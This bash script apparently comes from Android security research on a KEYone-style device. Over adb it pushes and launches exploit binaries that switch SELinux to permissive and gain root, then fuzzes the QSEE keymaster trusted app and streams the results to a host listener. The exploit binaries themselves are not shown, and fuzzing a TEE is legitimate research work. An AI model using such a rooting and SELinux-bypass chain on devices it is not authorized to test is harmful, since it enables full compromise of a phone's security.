#!/bin/bash
# Bounded, safe keymaster fuzz session in one root window.
# The client streams "SEND ..." lines to the host via adb reverse BEFORE each
# ioctl, so a TA hang that forces a wipe still leaves the culprit on the host.
cd /home/dev/deeps/keyone-re || exit 1
UPTIME_MIN=${UPTIME_MIN:-150}
GATE_MAX=${GATE_MAX:-20}
LOAD_MAX=${LOAD_MAX:-6}
HOG_MB=${HOG_MB:-256}
PORT=${PORT:-7777}
STREAM=/tmp/fuzz_stream_$(date +%H%M%S).log
echo "=== race_fuzz start $(date) settle=$UPTIME_MIN gate=$GATE_MAX hog=$HOG_MB port=$PORT s2=[${S2_BINS:-ghostlock-capA ghostlock-rootsh2}] ==="
timeout 120 adb wait-for-device || { echo NO_DEVICE; exit 2; }
adb push tools/qsee_client /data/local/tmp/qsee3 >/dev/null || echo PUSH_QSEE_FAIL
adb push tools/wait_mem.sh /data/local/tmp/wait_mem.sh >/dev/null || echo PUSH_MEM_FAIL
adb push exploits/root-key1/bin/ghostlock-selinux /data/local/tmp/ghostlock-selinux >/dev/null || echo PUSH_SELINUX_FAIL
adb push exploits/root-key1/bin/ghostlock-rootsh /data/local/tmp/ghostlock-rootsh >/dev/null || echo PUSH_ROOTSH_FAIL
adb push exploits/root-key1/bin/ghostlock-rootsh2 /data/local/tmp/ghostlock-rootsh2 >/dev/null || echo PUSH_ROOTSH2_FAIL
adb push exploits/root-key1/bin/ghostlock-capA /data/local/tmp/ghostlock-capA >/dev/null || echo PUSH_CAPA_FAIL
timeout 30 adb shell 'chmod 755 /data/local/tmp/qsee3 /data/local/tmp/ghostlock-selinux /data/local/tmp/ghostlock-rootsh /data/local/tmp/ghostlock-rootsh2 /data/local/tmp/ghostlock-capA; chmod 644 /data/local/tmp/wait_mem.sh'
timeout 120 adb shell 'i=0; while [ $i -lt 110 ]; do [ "$(getprop sys.boot_completed)" = 1 ] && break; sleep 1; i=$((i+1)); done; getprop sys.boot_completed'
timeout 30 adb shell 'rm -f /data/local/tmp/ghost_written /data/local/tmp/clientF.log /data/local/tmp/client_pid /data/local/tmp/fuzz_*.txt /data/local/tmp/root_go; sync'
echo "--- settle ---"
timeout 300 adb shell "i=0; while [ \$i -lt 300 ]; do u=\$(cut -d. -f1 /proc/uptime); [ \$u -ge $UPTIME_MIN ] && break; sleep 1; i=\$((i+1)); done; cat /proc/uptime"
echo "--- load settle (< ${LOAD_MAX}) ---"
timeout 400 adb shell "i=0; while [ \$i -lt 200 ]; do l=\$(cut -d' ' -f1 /proc/loadavg); li=\${l%.*}; [ \$li -lt $LOAD_MAX ] && break; sleep 2; i=\$((i+1)); done; cat /proc/loadavg"
echo "--- gate ---"
timeout 400 adb shell "sh /data/local/tmp/wait_mem.sh 45000 $GATE_MAX" 2>&1 | tail -3
echo "--- stage1 ---"
timeout 30 adb shell 'nohup /data/local/tmp/ghostlock-selinux > /data/local/tmp/selinux.log 2>&1 &'
sleep 8
GW=""
for _gi in 1 2 3; do
  GW=$(timeout 10 adb shell '[ -f /data/local/tmp/ghost_written ] && echo yes' 2>/dev/null | tr -d '\r')
  [ "$GW" = "yes" ] && break
  sleep 2
done
GE=""
for _gi in 1 2 3; do
  GE=$(timeout 10 adb shell getenforce 2>/dev/null | tr -d '\r')
  [ "$GE" = "Permissive" ] && break
  sleep 2
done
echo ">>>> GE=[$GE] GW=[$GW]"
# Do not burn the 1-2 min post-stage1 window on retries: if stage1 ran
# (ghost_written), go straight to stage2 even if the GE probe stalled.
if [ "$GE" != "Permissive" ] && [ "$GW" != "yes" ]; then
  echo NO_WIN
  timeout 20 adb shell "pkill -f /data/local/tmp/qsee3 2>/dev/null; true" >/dev/null 2>&1
  exit 3
fi
echo "--- reverse + host listener ---"
adb reverse tcp:$PORT tcp:$PORT >/dev/null 2>&1 || { echo REVERSE_FAIL; exit 2; }
rm -f "$STREAM"
python3 tools/fuzz_listen.py "$PORT" "$STREAM" >/dev/null 2>&1 &
LPID=$!
sleep 1
echo "--- kill leftover clients ---"
timeout 20 adb shell "pkill -f /data/local/tmp/qsee3 2>/dev/null; sleep 1; true" >/dev/null 2>&1
echo "--- arm fuzz client ---"
timeout 30 adb shell "nohup env LD_LIBRARY_PATH=/vendor/lib64:/system/lib64 FUZZ_TCP=127.0.0.1:$PORT FUZZ_NOFAULT=1 /data/local/tmp/qsee3 --wait-signal --fuzz --ta-wait 0 --hog-mb $HOG_MB > /data/local/tmp/clientF.log 2>&1 &"
timeout 20 adb shell 'i=0; while [ $i -lt 50 ]; do [ -s /data/local/tmp/client_pid ] && break; sleep 0.2; i=$((i+1)); done; echo armed'
echo "--- stage2 background rootsh ---"
S2_OK=0
for BIN in ${S2_BINS:-ghostlock-capA ghostlock-rootsh2}; do
  adb shell "cd /data/local/tmp && rm -f root_go; nohup ./$BIN > /data/local/tmp/$BIN.log 2>&1 &" >/dev/null 2>&1
  echo ">> launched $BIN"
  DEVLOST=0
  for i in $(seq 1 75); do
    st=$(timeout 6 adb get-state 2>/dev/null | tr -d '\r')
    if [ "$st" != "device" ]; then
      sleep 3
      st=$(timeout 8 adb get-state 2>/dev/null | tr -d '\r')
      [ "$st" = "device" ] || { DEVLOST=1; break; }
    fi
    r=$(timeout 6 adb shell '[ -f /data/local/tmp/root_go ] && echo yes || grep -q "signal setuid ok=1" /data/local/tmp/clientF.log && echo yes || echo no' 2>/dev/null | tr -d '\r')
    [ "$r" = "yes" ] && { S2_OK=1; break; }
    # if the exploit process already exited without root_go, it aborted
    # (e.g. U3 precondition); move to the next attempt immediately.
    if [ $((i % 3)) -eq 0 ]; then
      alive=$(timeout 6 adb shell "pidof $BIN 2>/dev/null | wc -l" 2>/dev/null | tr -d '\r')
      [ "$alive" = "0" ] && { echo ">> $BIN exited without root"; break; }
    fi
    sleep 2
  done
  [ "$S2_OK" = 1 ] && break
  [ "$DEVLOST" = 1 ] && { echo ">> device lost during $BIN"; break; }
done
if [ "$S2_OK" != 1 ]; then echo ">>>> STAGE2_FAILED"; kill $LPID 2>/dev/null; adb shell "pkill -f /data/local/tmp/qsee3 2>/dev/null; true" >/dev/null 2>&1; exit 4; fi
echo ">>>> STAGE2_OK"
echo "--- wait fuzz ---"
DONE=0
for i in $(seq 1 300); do
  n=$(timeout 6 adb shell 'grep -c "fuzz log written" /data/local/tmp/clientF.log 2>/dev/null' 2>/dev/null | tr -d '\r')
  [ -n "$n" ] && [ "$n" -ge 1 ] && { DONE=1; break; }
  st=$(timeout 5 adb get-state 2>/dev/null | tr -d '\r')
  [ "$st" = "device" ] || { echo "ADB_LOST (stream preserved)"; break; }
  sleep 2
done
echo ">>>> FUZZ_DONE=$DONE"
kill $LPID 2>/dev/null
echo "=== host stream tail ==="
tail -30 "$STREAM" 2>/dev/null
timeout 20 adb shell 'ls -l /data/local/tmp/fuzz_*.txt 2>/dev/null' | tr -d '\r' | while read f _ _ _ _ _ _ _ _ p; do :; done
timeout 20 adb shell 'ls /data/local/tmp/fuzz_*.txt 2>/dev/null' | tr -d '\r' | while read f; do [ -n "$f" ] && timeout 60 adb pull "$f" "/tmp/$(basename "$f")" >/dev/null 2>&1; done
ls -l /tmp/fuzz_*.txt 2>/dev/null
echo "=== race_fuzz end $(date) ==="
